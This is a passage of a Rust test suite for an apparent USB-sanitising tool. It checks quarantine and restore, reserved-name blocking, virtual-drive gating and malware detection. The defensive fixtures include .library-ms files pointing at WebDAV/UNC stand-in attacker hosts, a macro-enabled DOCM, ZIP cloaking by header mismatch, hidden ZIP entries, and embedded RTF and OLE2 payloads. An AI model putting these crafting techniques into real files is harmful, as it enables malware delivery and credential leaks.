    let err_pp = ProvisionPipeline::execute(&backend, &req_passphrase, None, |_| {}).unwrap_err();
    assert_eq!(err_pp.code, ErrorCode::Err13BitLockerRecoveryGuard);

    // 3. Mount: `/dev/sr0` excluded + `/sys/block/dm-0/slaves/` USB traversal vs hybrid internal+USB rejection
    let mounts = parse_linux_proc_mounts("/dev/sr0 /media/cdrom iso9660 ro 0 0\n/dev/sdb1 /media/usb vfat rw 0 0\n");
    assert_eq!(mounts.len(), 1);
    assert_eq!(mounts[0].device, "/dev/sdb1");

    let sys = tempdir().unwrap();
    fs::create_dir_all(sys.path().join("dm-0/slaves/sdb1")).unwrap();
    fs::create_dir_all(sys.path().join("sdb")).unwrap();
    fs::write(sys.path().join("sdb/removable"), b"1\n").unwrap();
    let mut visited = HashSet::new();
    assert!(is_linux_block_removable_or_usb_in(
        sys.path(),
        "dm-0",
        0,
        &mut visited
    ));

    // Hybrid dm-1 backed by BOTH sdb1 (removable) and nvme0n1p2 (non-removable) MUST be rejected!
    fs::create_dir_all(sys.path().join("dm-1/slaves/sdb1")).unwrap();
    fs::create_dir_all(sys.path().join("dm-1/slaves/nvme0n1p2")).unwrap();
    fs::create_dir_all(sys.path().join("nvme0n1")).unwrap();
    fs::write(sys.path().join("nvme0n1/removable"), b"0\n").unwrap();
    let mut visited2 = HashSet::new();
    assert!(!is_linux_block_removable_or_usb_in(
        sys.path(),
        "dm-1",
        0,
        &mut visited2
    ));
}

#[test]
fn v333_bug01_quarantined_macos_bundle_dirs_listed_and_restored_safely() {
    let usb = tempdir().unwrap();

    // 1. Quarantine EvilApp.app directory bundle + Helper.workflow bundle
    let app_macos = usb.path().join("EvilApp.app/Contents/MacOS");
    fs::create_dir_all(&app_macos).unwrap();
    fs::write(app_macos.join("run"), b"#!/bin/sh\necho payload\n").unwrap();
    fs::write(
        usb.path().join("EvilApp.app/Contents/Info.plist"),
        b"<plist><dict><key>CFBundleName</key><string>EvilApp</string></dict></plist>",
    )
    .unwrap();

    let wf_dir = usb.path().join("Helper.workflow/Contents");
    fs::create_dir_all(&wf_dir).unwrap();
    fs::write(wf_dir.join("document.wflow"), b"<plist/>").unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(app_macos.join("run"), fs::Permissions::from_mode(0o755)).unwrap();
    }

    let clean = clean_usb(usb.path(), None).unwrap();
    assert_eq!(clean.quarantined_count, 2);
    assert!(!usb.path().join("EvilApp.app").exists());
    assert!(!usb.path().join("Helper.workflow").exists());

    // 2. list_quarantine MUST list both bundle directories with deterministic SHA-256 and byte sums
    let listed = list_quarantine(usb.path()).unwrap();
    assert_eq!(listed.len(), 2);
    let app_item = listed
        .iter()
        .find(|i| i.quarantine_name.contains("EvilApp"))
        .expect("EvilApp.app bundle must appear in list_quarantine");
    let expected_app_bytes = b"#!/bin/sh\necho payload\n".len()
        + b"<plist><dict><key>CFBundleName</key><string>EvilApp</string></dict></plist>".len();
    assert_eq!(app_item.size_bytes, expected_app_bytes as u64);
    assert_eq!(app_item.sha256.len(), 64);

    let wf_item = listed
        .iter()
        .find(|i| i.quarantine_name.contains("Helper"))
        .expect("Helper.workflow bundle must appear in list_quarantine");
    assert_eq!(wf_item.size_bytes, b"<plist/>".len() as u64);

    // 3. restore_from_quarantine restores full directory tree without losing files or keeping +x bits
    let rep_app =
        restore_from_quarantine(usb.path(), &app_item.quarantine_name, Some("EvilApp.app"))
            .unwrap();
    assert_eq!(rep_app.restored_to, "EvilApp.app");
    let restored_run = usb.path().join("EvilApp.app/Contents/MacOS/run");
    let restored_plist = usb.path().join("EvilApp.app/Contents/Info.plist");
    assert_eq!(fs::read(&restored_run).unwrap(), b"#!/bin/sh\necho payload\n");
    assert!(restored_plist.is_file());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(&restored_run).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode & 0o111, 0, "Restored bundle file must have zero execute bits");
    }

    // 4. Collision-safe restore when target directory already exists
    fs::create_dir_all(usb.path().join("Restored.workflow")).unwrap();
    let rep_wf = restore_from_quarantine(
        usb.path(),
        &wf_item.quarantine_name,
        Some("Restored.workflow"),
    )
    .unwrap();
    assert_eq!(rep_wf.restored_to, "Restored_restored_1.workflow");
    assert!(usb
        .path()
        .join("Restored_restored_1.workflow/Contents/document.wflow")
        .is_file());
    assert!(list_quarantine(usb.path()).unwrap().is_empty());

    // 5. Reject quarantined bundle containing an internal symlink (fail-closed, zero partial output)
    #[cfg(unix)]
    {
        let external = tempdir().unwrap();
        let secret = external.path().join("host_secret.txt");
        fs::write(&secret, b"TOP_SECRET").unwrap();

        let q_bundle = usb.path().join(".usbat_quarantine/sneaky_bundle.quarantined/Contents");
        fs::create_dir_all(&q_bundle).unwrap();
        fs::write(q_bundle.join("ok.txt"), b"ok").unwrap();
        std::os::unix::fs::symlink(&secret, q_bundle.join("escape_link")).unwrap();

        let err = restore_from_quarantine(
            usb.path(),
            "sneaky_bundle.quarantined",
            Some("Sneaky.app"),
        )
        .unwrap_err();
        assert_eq!(err.code, ErrorCode::Err02InvalidInput);
        assert!(!usb.path().join("Sneaky.app").exists());
        assert!(usb
            .path()
            .join(".usbat_quarantine/sneaky_bundle.quarantined")
            .exists());
    }
}

#[test]
fn v333_bug02_safe_copy_collision_and_windows_reserved_path_hardening() {
    let usb = tempdir().unwrap();
    let dest = tempdir().unwrap();

    // Clean BaoCao.docx + weaponized BaoCao.docm + internal-space doc "Bao Cao 2026.docx"
    let clean_docx = build_zip_bytes(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>"#,
        ),
        (
            "_rels/.rels",
            br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>"#,
        ),
        (
            "word/document.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Clean DOCX</w:t></w:r></w:p></w:body></w:document>"#,
        ),
    ]);
    let weaponized_docm = build_zip_bytes(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/><Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>"#,
        ),
        (
            "_rels/.rels",
            br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>"#,
        ),
        (
            "word/_rels/document.xml.rels",
            br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>"#,
        ),
        (
            "word/document.xml",
            br#"<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Disarmed DOCM</w:t></w:r></w:p></w:body></w:document>"#,
        ),
        ("word/vbaProject.bin", b"\xD0\xCF\x11\xE0FAKE_VBA_MACRO"),
    ]);

    fs::write(usb.path().join("BaoCao.docx"), &clean_docx).unwrap();
    fs::write(usb.path().join("BaoCao.docm"), &weaponized_docm).unwrap();
    fs::write(usb.path().join("Bao Cao 2026.docx"), &clean_docx).unwrap();

    // On Unix/macOS hosts, attackers/users can also plant Windows-illegal filenames on USB
    #[cfg(unix)]
    {
        fs::write(usb.path().join("CON.txt"), b"dos device").unwrap();
        fs::write(usb.path().join("NUL.pdf"), b"%PDF-1.7\n").unwrap();
        fs::write(usb.path().join("trailing_dot."), b"bad trailing dot").unwrap();
        fs::write(usb.path().join("trailing_space "), b"bad trailing space").unwrap();
        fs::write(usb.path().join("ads:stream.txt"), b"ntfs ads colon").unwrap();
        fs::write(usb.path().join("COM\u{00B9}.txt"), b"superscript com1").unwrap();
    }

    let report = safe_copy_from_usb(usb.path(), dest.path(), &SafeCopyOptions::default()).unwrap();
    assert_eq!(report.disarmed_count, 1);
    assert_eq!(report.copied_count, 2); // BaoCao.docx + "Bao Cao 2026.docx"

    assert!(dest.path().join("BaoCao.docx").is_file());
    assert!(dest.path().join("BaoCao_2.docx").is_file());
    assert!(dest.path().join("Bao Cao 2026.docx").is_file());
    assert!(inspect_file_bytes("BaoCao.docx", &fs::read(dest.path().join("BaoCao.docx")).unwrap()).is_empty());
    assert!(inspect_file_bytes("BaoCao_2.docx", &fs::read(dest.path().join("BaoCao_2.docx")).unwrap()).is_empty());

    let dest_rels: Vec<&str> = report
        .items
        .iter()
        .filter_map(|i| i.dest_rel.as_deref())
        .collect();
    assert!(dest_rels.contains(&"BaoCao.docx"));
    assert!(dest_rels.contains(&"BaoCao_2.docx"));
    assert!(dest_rels.contains(&"Bao Cao 2026.docx"));

    #[cfg(unix)]
    {
        assert_eq!(report.blocked_count, 6);
        for blocked_name in [
            "CON.txt",
            "NUL.pdf",
            "trailing_dot.",
            "trailing_space ",
            "ads:stream.txt",
            "COM\u{00B9}.txt",
        ] {
            assert!(
                report
                    .items
                    .iter()
                    .any(|i| i.source_rel == blocked_name && i.status == "BLOCKED" && i.dest_rel.is_none()),
                "Expected '{}' to be BLOCKED gracefully in safe_copy_from_usb",
                blocked_name
            );
        }
    }

    // Verify restore_from_quarantine also rejects Windows reserved/trailing/ADS dest_rel on all OSes
    let q_dir = usb.path().join(".usbat_quarantine");
    fs::create_dir_all(&q_dir).unwrap();
    fs::write(q_dir.join("ok.quarantined"), b"data").unwrap();
    for bad_dest in [
        "CON.txt",
        "NUL.pdf",
        "CLOCK$.bin",
        "COM\u{00B9}.txt",
        "LPT\u{00B2}.docx",
        "trailing_dot.",
        "bad_dir /file.txt",
        "ads:stream.txt",
    ] {
        let err = restore_from_quarantine(usb.path(), "ok.quarantined", Some(bad_dest))
            .expect_err(&format!("Expected restore dest '{}' to be rejected", bad_dest));
        assert_eq!(err.code, ErrorCode::Err02InvalidInput);
    }
}

#[test]
fn v333_bug05a_shield_catches_new_vectors_on_disk_and_in_zip() {
    // 1. .library-ms & .searchconnector-ms: plain XML -> High, WebDAV/UNC/http/https/DavWWWRoot -> Critical
    let plain_lib = br#"<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList>
</libraryDescription>"#;
    let f_lib_plain = inspect_file_bytes("Docs.library-ms", plain_lib);
    assert!(f_lib_plain.iter().any(|f| {
        f.kind == ThreatKind::MaliciousShortcutLnk
            && f.severity == ThreatSeverity::High
            && f.quarantine_recommended
    }));

    for evil_lib in [
        br#"<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>http://attacker.example/webdav/payload</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"#.as_slice(),
        br#"<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>https://evil.example/share</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"#.as_slice(),
        br#"<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>\\10.0.0.5\DavWWWRoot\share</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"#.as_slice(),
        br#"<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>\\?\UNC\evil.local\share</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"#.as_slice(),
        br#"<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription><simpleLocation><url>file://192.168.1.50/share</url></simpleLocation></searchConnectorDescription></searchConnectorDescriptionList></libraryDescription>"#.as_slice(),
    ] {
        let f_lib_crit = inspect_file_bytes("Trap.library-ms", evil_lib);
        assert!(
            f_lib_crit.iter().any(|f| {
                f.kind == ThreatKind::MaliciousShortcutLnk
                    && f.severity == ThreatSeverity::Critical
                    && f.quarantine_recommended
            }),
            "Expected Critical WebDAV/UNC .library-ms finding for {:?}",
            String::from_utf8_lossy(evil_lib)
        );
    }

    let evil_sc = br#"<searchConnectorDescription xmlns="http://schemas.microsoft.com/windows/2009/searchConnector"><simpleLocation><url>\\attacker.local\share</url></simpleLocation></searchConnectorDescription>"#;
    assert!(inspect_file_bytes("Search.searchconnector-ms", evil_sc)
        .iter()
        .any(|f| {
            f.kind == ThreatKind::MaliciousShortcutLnk
                && f.severity == ThreatSeverity::Critical
                && f.quarantine_recommended
        }));

    // 2. All newly covered executable/script/MotW/macOS extensions directly on disk AND inside .zip
    let expected_cases: &[(&str, ThreatKind, ThreatSeverity)] = &[
        ("App.appimage", ThreatKind::ExecutableBinary, ThreatSeverity::Critical),
        ("Admin.msc", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Fix.diagcab", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Settings.settingcontent-ms", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("ClickOnce.application", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Ref.appref-ms", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Pkg.msix", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Bundle.msixbundle", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Store.appx", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Store.appxbundle", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Shell.terminal", ThreatKind::DangerousScript, ThreatSeverity::High),
        ("Docs.library-ms", ThreatKind::MaliciousShortcutLnk, ThreatSeverity::High),
        ("Find.searchconnector-ms", ThreatKind::MaliciousShortcutLnk, ThreatSeverity::High),
    ];

    for &(fname, expected_kind, expected_sev) in expected_cases {
        let direct = inspect_file_bytes(fname, b"<payload/>");
        assert!(
            direct.iter().any(|f| {
                f.kind == expected_kind && f.severity == expected_sev && f.quarantine_recommended
            }),
            "Direct scan must catch '{}': {:?}",
            fname,
            direct
        );

        let zip_bytes = build_zip_bytes(&[(fname, b"<payload/>")]);
        let zipped = inspect_file_bytes("pack.zip", &zip_bytes);
        let expected_zip_kind = if expected_kind == ThreatKind::ExecutableBinary {
            ThreatKind::ExecutableBinary
        } else {
            ThreatKind::DangerousScript
        };
        assert!(
            zipped.iter().any(|f| f.kind == expected_zip_kind && f.quarantine_recommended),
            "ZIP inner scan must catch '{}': {:?}",
            fname,
            zipped
        );
    }

    // 3. Double-extension spoof using new extensions (e.g. .pdf.library-ms, .pdf.appimage)
    assert!(inspect_file_bytes("Invoice.pdf.library-ms", b"<x/>")
        .iter()
        .any(|f| f.kind == ThreatKind::DoubleExtensionSpoof && f.severity == ThreatSeverity::Critical));
    assert!(inspect_file_bytes("Report.pdf.appimage", b"ELF")
        .iter()
        .any(|f| f.kind == ThreatKind::DoubleExtensionSpoof && f.severity == ThreatSeverity::Critical));
}

#[test]
fn v334_lab_vhdx_guard_blocks_by_default_and_caps_2gib() {
    assert_eq!(MAX_LAB_VHDX_SIZE_BYTES, 2 * 1024 * 1024 * 1024);

    let mut vhdx_1g = MockBackend::sample_removable_usb('V');
    vhdx_1g.bus_type = BusType::Virtual;
    vhdx_1g.removable_media = false;
    vhdx_1g.incurs_seek_penalty = false;
    vhdx_1g.size_bytes = 1024 * 1024 * 1024; // 1 GiB

    // 1. Virtual drive is blocked by default (even if allow_fixed_usb_override = true)
    assert!(matches!(
        evaluate_drive_safety(&vhdx_1g, &SafetyPolicy::default()),
        DriveSafetyVerdict::Blocked { .. }
    ));
    let fixed_only_policy = SafetyPolicy {
        allow_fixed_usb_override: true,
        allow_lab_vhdx_bus: false,
        ..SafetyPolicy::default()
    };
    assert!(matches!(
        evaluate_drive_safety(&vhdx_1g, &fixed_only_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let backend_default = MockBackend::with_drives(vec![vhdx_1g.clone()]);
    let req_default = ProvisionRequest {
        target_drive_letter: 'V',
        confirmed_drive_letter: 'V',
        expected_volume_guid: vhdx_1g.volume_guid.clone(),
        expected_serial: vhdx_1g.serial_number.clone(),
        allow_fixed_usb_override: true,
        allow_lab_vhdx_bus: false,
        volume_label: "VHDX_LAB".to_string(),
        data_dir_name: "DATA_2345ABCD".to_string(),
        profile: ProvisionProfile::DataOnlyNoExec,
        format_mode: FormatMode::QuickNtfs,
        include_autorun_icon: false,
        bitlocker: None,
        unit_id: "LAB01".to_string(),
        signing_key_hex: None,
        dry_run: false,
        operator_id: "op".to_string(),
        workstation_name: "ws".to_string(),
    };
    let err_default = ProvisionPipeline::execute(&backend_default, &req_default, None, |_| {})
        .unwrap_err();
    assert_eq!(err_default.code, ErrorCode::Err03UnsafeDriveBlocked);

    // Policy enabling lab VHDX gate (with fixed-media override, matching mounted VHDX properties)
    let lab_policy = SafetyPolicy {
        allow_fixed_usb_override: true,
        allow_lab_vhdx_bus: true,
        ..SafetyPolicy::default()
    };

    // 2. Virtual drive > 2 GiB (and 0 bytes) is blocked even with allow_lab_vhdx_bus = true
    let mut vhdx_over_1b = vhdx_1g.clone();
    vhdx_over_1b.size_bytes = MAX_LAB_VHDX_SIZE_BYTES + 1;
    assert!(matches!(
        evaluate_drive_safety(&vhdx_over_1b, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let mut vhdx_3g = vhdx_1g.clone();
    vhdx_3g.size_bytes = 3 * 1024 * 1024 * 1024;
    assert!(matches!(
        evaluate_drive_safety(&vhdx_3g, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let mut vhdx_zero = vhdx_1g.clone();
    vhdx_zero.size_bytes = 0;
    assert!(matches!(
        evaluate_drive_safety(&vhdx_zero, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let backend_over = MockBackend::with_drives(vec![vhdx_over_1b.clone()]);
    let mut req_over = req_default.clone();
    req_over.allow_lab_vhdx_bus = true;
    let err_over = ProvisionPipeline::execute(&backend_over, &req_over, None, |_| {}).unwrap_err();
    assert_eq!(err_over.code, ErrorCode::Err03UnsafeDriveBlocked);

    // 3. Virtual drive with is_system_or_boot, has_pagefile_or_hiber, or C: is blocked even with allow_lab_vhdx_bus = true
    let mut vhdx_sys = vhdx_1g.clone();
    vhdx_sys.is_system_or_boot = true;
    assert!(matches!(
        evaluate_drive_safety(&vhdx_sys, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let mut vhdx_pagefile = vhdx_1g.clone();
    vhdx_pagefile.has_pagefile_or_hiber = true;
    assert!(matches!(
        evaluate_drive_safety(&vhdx_pagefile, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let mut vhdx_c = vhdx_1g.clone();
    vhdx_c.drive_letter = 'C';
    assert!(matches!(
        evaluate_drive_safety(&vhdx_c, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    // 4. SATA / NVMe drives remain hard-blocked even with allow_lab_vhdx_bus = true
    let mut sata_drive = vhdx_1g.clone();
    sata_drive.bus_type = BusType::Sata;
    assert!(matches!(
        evaluate_drive_safety(&sata_drive, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    let mut nvme_drive = vhdx_1g.clone();
    nvme_drive.bus_type = BusType::Nvme;
    assert!(matches!(
        evaluate_drive_safety(&nvme_drive, &lab_policy),
        DriveSafetyVerdict::Blocked { .. }
    ));

    // 5. Virtual non-system <= 2 GiB drive IS allowed with explicit warning + succeeds end-to-end
    let mut vhdx_2g_exact = vhdx_1g.clone();
    vhdx_2g_exact.size_bytes = MAX_LAB_VHDX_SIZE_BYTES;
    for candidate in [&vhdx_1g, &vhdx_2g_exact] {
        match evaluate_drive_safety(candidate, &lab_policy) {
            DriveSafetyVerdict::Allowed { warnings } => {
                assert!(
                    warnings.iter().any(|w| {
                        w.contains("CẢNH BÁO LAB VHDX") && w.contains("--allow-lab-vhdx-bus")
                    }),
                    "Expected explicit lab VHDX warning, got: {:?}",
                    warnings
                );
            }
            other => panic!("Expected Allowed with lab warning, got {:?}", other),
        }
    }

    let backend_ok = MockBackend::with_drives(vec![vhdx_2g_exact.clone()]);
    let mut req_ok = req_default;
    req_ok.allow_lab_vhdx_bus = true;
    let res = ProvisionPipeline::execute(&backend_ok, &req_ok, None, |_| {}).unwrap();
    assert!(res.success);
    assert_eq!(res.verify_report.unwrap().status, VerifyStatus::Pass);
}

#[test]
fn v335_zip_cloaking_lfh_cdfh_mismatch_and_unindexed_gap_detected() {
    // 1. Clean ZIP containing a stored clean inner ZIP must NOT false-positive on covered PK\x03\x04 payload
    let clean_inner = build_zip_bytes(&[("hello.txt", b"clean inner text")]);
    let mut stored_cursor = Cursor::new(Vec::new());
    {
        let mut w = ZipWriter::new(&mut stored_cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
        w.start_file("nested_clean.zip", opts).unwrap();
        w.write_all(&clean_inner).unwrap();
        w.finish().unwrap();
    }
    let clean_outer = stored_cursor.into_inner();
    assert!(
        inspect_file_bytes("clean_nested.zip", &clean_outer).is_empty(),
        "Stored clean inner ZIP inside covered entry span must not trigger Zip Cloaking"
    );

    // 2. LFH/CDFH filename mismatch (Zip Cloaking: LFH says "evil_drop.exe", CDFH says "safe_note.txt")
    let mut cloaked_name_zip = build_zip_bytes(&[("safe_note.txt", b"benign text")]);
    assert_eq!(&cloaked_name_zip[0..4], b"PK\x03\x04");
    assert_eq!(&cloaked_name_zip[30..43], b"safe_note.txt");
    cloaked_name_zip[30..43].copy_from_slice(b"evil_drop.exe");

    let findings_mismatch = inspect_file_bytes("cloaked.zip", &cloaked_name_zip);
    assert!(
        findings_mismatch.iter().any(|f| {
            f.kind == ThreatKind::ZipBombOrEncrypted
                && f.quarantine_recommended
                && f.detected_magic.as_deref() == Some("ZIP/Cloaking")
        }),
        "Expected ZIP/Cloaking LFH/CDFH mismatch finding, got {:?}",
        findings_mismatch
    );

    // 3. OOXML LFH/CDFH mismatch must also be rejected fail-closed by disarm_ooxml_bytes
    let mut cloaked_docx = build_zip_bytes(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>"#,
        ),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
    ]);
    // Patch first entry LFH name "[Content_Types].xml" -> "[Content_Typex].xml"
    assert_eq!(&cloaked_docx[30..49], b"[Content_Types].xml");
    cloaked_docx[43] = b'x';
    assert!(disarm_ooxml_bytes(&cloaked_docx, "docx").is_err());

    // 4. Unindexed hidden PK\x03\x04 LFH injected in gap before Central Directory
    let base_zip = build_zip_bytes(&[("doc.txt", b"valid document")]);
    let cd_start = {
        let arch = ZipArchive::new(Cursor::new(&base_zip)).unwrap();
        arch.central_directory_start() as usize
    };
    let eocd_pos = base_zip
        .windows(4)
        .rposition(|w| w == b"PK\x05\x06")
        .expect("EOCD signature present");

    let mut hidden_lfh = Vec::new();
    hidden_lfh.extend_from_slice(b"PK\x03\x04");
    hidden_lfh.extend_from_slice(&[0u8; 22]);
    hidden_lfh.extend_from_slice(&8u16.to_le_bytes());
    hidden_lfh.extend_from_slice(&0u16.to_le_bytes());
    hidden_lfh.extend_from_slice(b"hide.exe");
    let delta = hidden_lfh.len() as u32;

    let mut gap_zip = Vec::with_capacity(base_zip.len() + hidden_lfh.len());
    gap_zip.extend_from_slice(&base_zip[..cd_start]);
    gap_zip.extend_from_slice(&hidden_lfh);
    gap_zip.extend_from_slice(&base_zip[cd_start..]);
    let eocd_cd_off_pos = eocd_pos + hidden_lfh.len() + 16;
    let orig_cd_off = u32::from_le_bytes(gap_zip[eocd_cd_off_pos..eocd_cd_off_pos + 4].try_into().unwrap());
    gap_zip[eocd_cd_off_pos..eocd_cd_off_pos + 4]
        .copy_from_slice(&(orig_cd_off + delta).to_le_bytes());

    let findings_gap = inspect_file_bytes("hidden_gap.zip", &gap_zip);
    assert!(
        findings_gap.iter().any(|f| {
            f.kind == ThreatKind::ZipBombOrEncrypted
                && f.quarantine_recommended
                && f.detected_magic.as_deref() == Some("ZIP/Cloaking")
        }),
        "Expected unindexed PK\\x03\\x04 gap Zip Cloaking finding, got {:?}",
        findings_gap
    );
}

#[test]
fn v335_ooxml_afchunk_ole2_nested_zip_and_nested_depth_fail_closed() {
    let ct_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"#;
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"#;

    // 1. aFChunk relationship + embedded RTF payload in word/afchunk.rtf
    let afchunk_doc = br#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p><w:altChunk r:id="rId9"/></w:body>
</w:document>"#;
    let afchunk_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="afchunk.rtf"/>
</Relationships>"#;
    let rtf_payload = br"{\rtf1\ansi {\*\objdata 0105000002000000}}";
    let docx_afchunk = build_zip_bytes(&[
        ("[Content_Types].xml", ct_xml),
        ("_rels/.rels", root_rels),
        ("word/document.xml", afchunk_doc),
        ("word/_rels/document.xml.rels", afchunk_rels),
        ("word/afchunk.rtf", rtf_payload),
    ]);
    let af_findings = inspect_file_bytes("afchunk_trap.docx", &docx_afchunk);
    assert!(
        af_findings
            .iter()
            .any(|f| f.kind == ThreatKind::DangerousScript && f.quarantine_recommended),
        "Embedded RTF in OOXML non-XML part must be flagged & quarantine_recommended: {:?}",
        af_findings
    );
    assert!(
        af_findings
            .iter()
            .any(|f| f.kind == ThreatKind::OfficeMacroOrActive),
        "aFChunk rel must also trigger OfficeMacroOrActive: {:?}",
        af_findings
    );
    let disarmed_af = disarm_ooxml_bytes(&docx_afchunk, "docx").unwrap();
    let mut dis_arch = ZipArchive::new(Cursor::new(&disarmed_af.clean_bytes)).unwrap();
    assert!(dis_arch.by_name("word/afchunk.rtf").is_err());
    let mut clean_doc_xml = String::new();
    dis_arch
        .by_name("word/document.xml")
        .unwrap()
        .read_to_string(&mut clean_doc_xml)
        .unwrap();
    assert!(!clean_doc_xml.contains("altChunk"));

    // 2. Embedded OLE2 CFBF package (olePackage / package relationship + D0 CF 11 E0 A1 B1 1A E1)
    let ole_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/olePackage" Target="embeddings/olePackage1.bin"/>
</Relationships>"#;
    let mut ole2_blob = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    ole2_blob.extend_from_slice(b"OLE_PACKAGE_PAYLOAD");
    let docx_ole = build_zip_bytes(&[
        ("[Content_Types].xml", ct_xml),
        ("_rels/.rels", root_rels),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
        ("word/_rels/document.xml.rels", ole_rels),
        ("word/embeddings/olePackage1.bin", &ole2_blob),
    ]);
    let ole_findings = inspect_file_bytes("ole_pkg.docx", &docx_ole);
    assert!(
        ole_findings
            .iter()
            .any(|f| f.kind == ThreatKind::DangerousScript && f.quarantine_recommended),
        "Embedded OLE2 non-XML part must be flagged & quarantine_recommended: {:?}",
        ole_findings
    );
    let disarmed_ole = disarm_ooxml_bytes(&docx_ole, "docx").unwrap();
    let mut ole_arch = ZipArchive::new(Cursor::new(&disarmed_ole.clean_bytes)).unwrap();
    assert!(ole_arch.by_name("word/embeddings/olePackage1.bin").is_err());

    // 3. Disguised nested ZIP inside OOXML media part (word/media/stealth.png containing evil.exe)
    let nested_evil_zip = build_zip_bytes(&[("evil.exe", b"MZ\x90\x00")]);
    let docx_nested_zip = build_zip_bytes(&[
        ("[Content_Types].xml", ct_xml),
        ("_rels/.rels", root_rels),
        ("word/document.xml", b"<w:document><w:body/></w:document>"),
